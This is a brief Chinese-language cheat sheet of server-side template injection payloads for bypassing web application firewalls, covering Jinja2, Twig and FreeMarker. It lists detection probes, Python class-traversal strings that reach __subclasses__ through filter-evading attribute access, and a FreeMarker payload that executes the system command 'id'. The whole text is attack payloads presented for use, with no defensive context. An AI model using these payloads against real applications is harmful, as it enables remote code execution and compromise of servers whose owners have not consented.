# SSTI WAF绕过

## Jinja2绕过

### 基础检测

```text
{{7*7}}
{{config}}
```

### 编码绕过

```text
{{request['application']['__class__']['__bases__']}}
{{request|attr('application')|attr('__class__')|attr('__bases__')}}
```

### 字符串拼接

```text
{{''.__class__.__mro__[2].__subclasses__()}}
{{(x for x in [1]).__class__.__bases__[0].__subclasses__()}}
```

---

## Twig绕过

```text
{{7*7}}
{{_self.env.display.block_name}}
{{_self.env.getLoader().getTemplate('test').render()}}
```

---

## FreeMarker绕过

```text
${7*7}
${"freemarker.template.utility.Execute"?new()("id")}
```
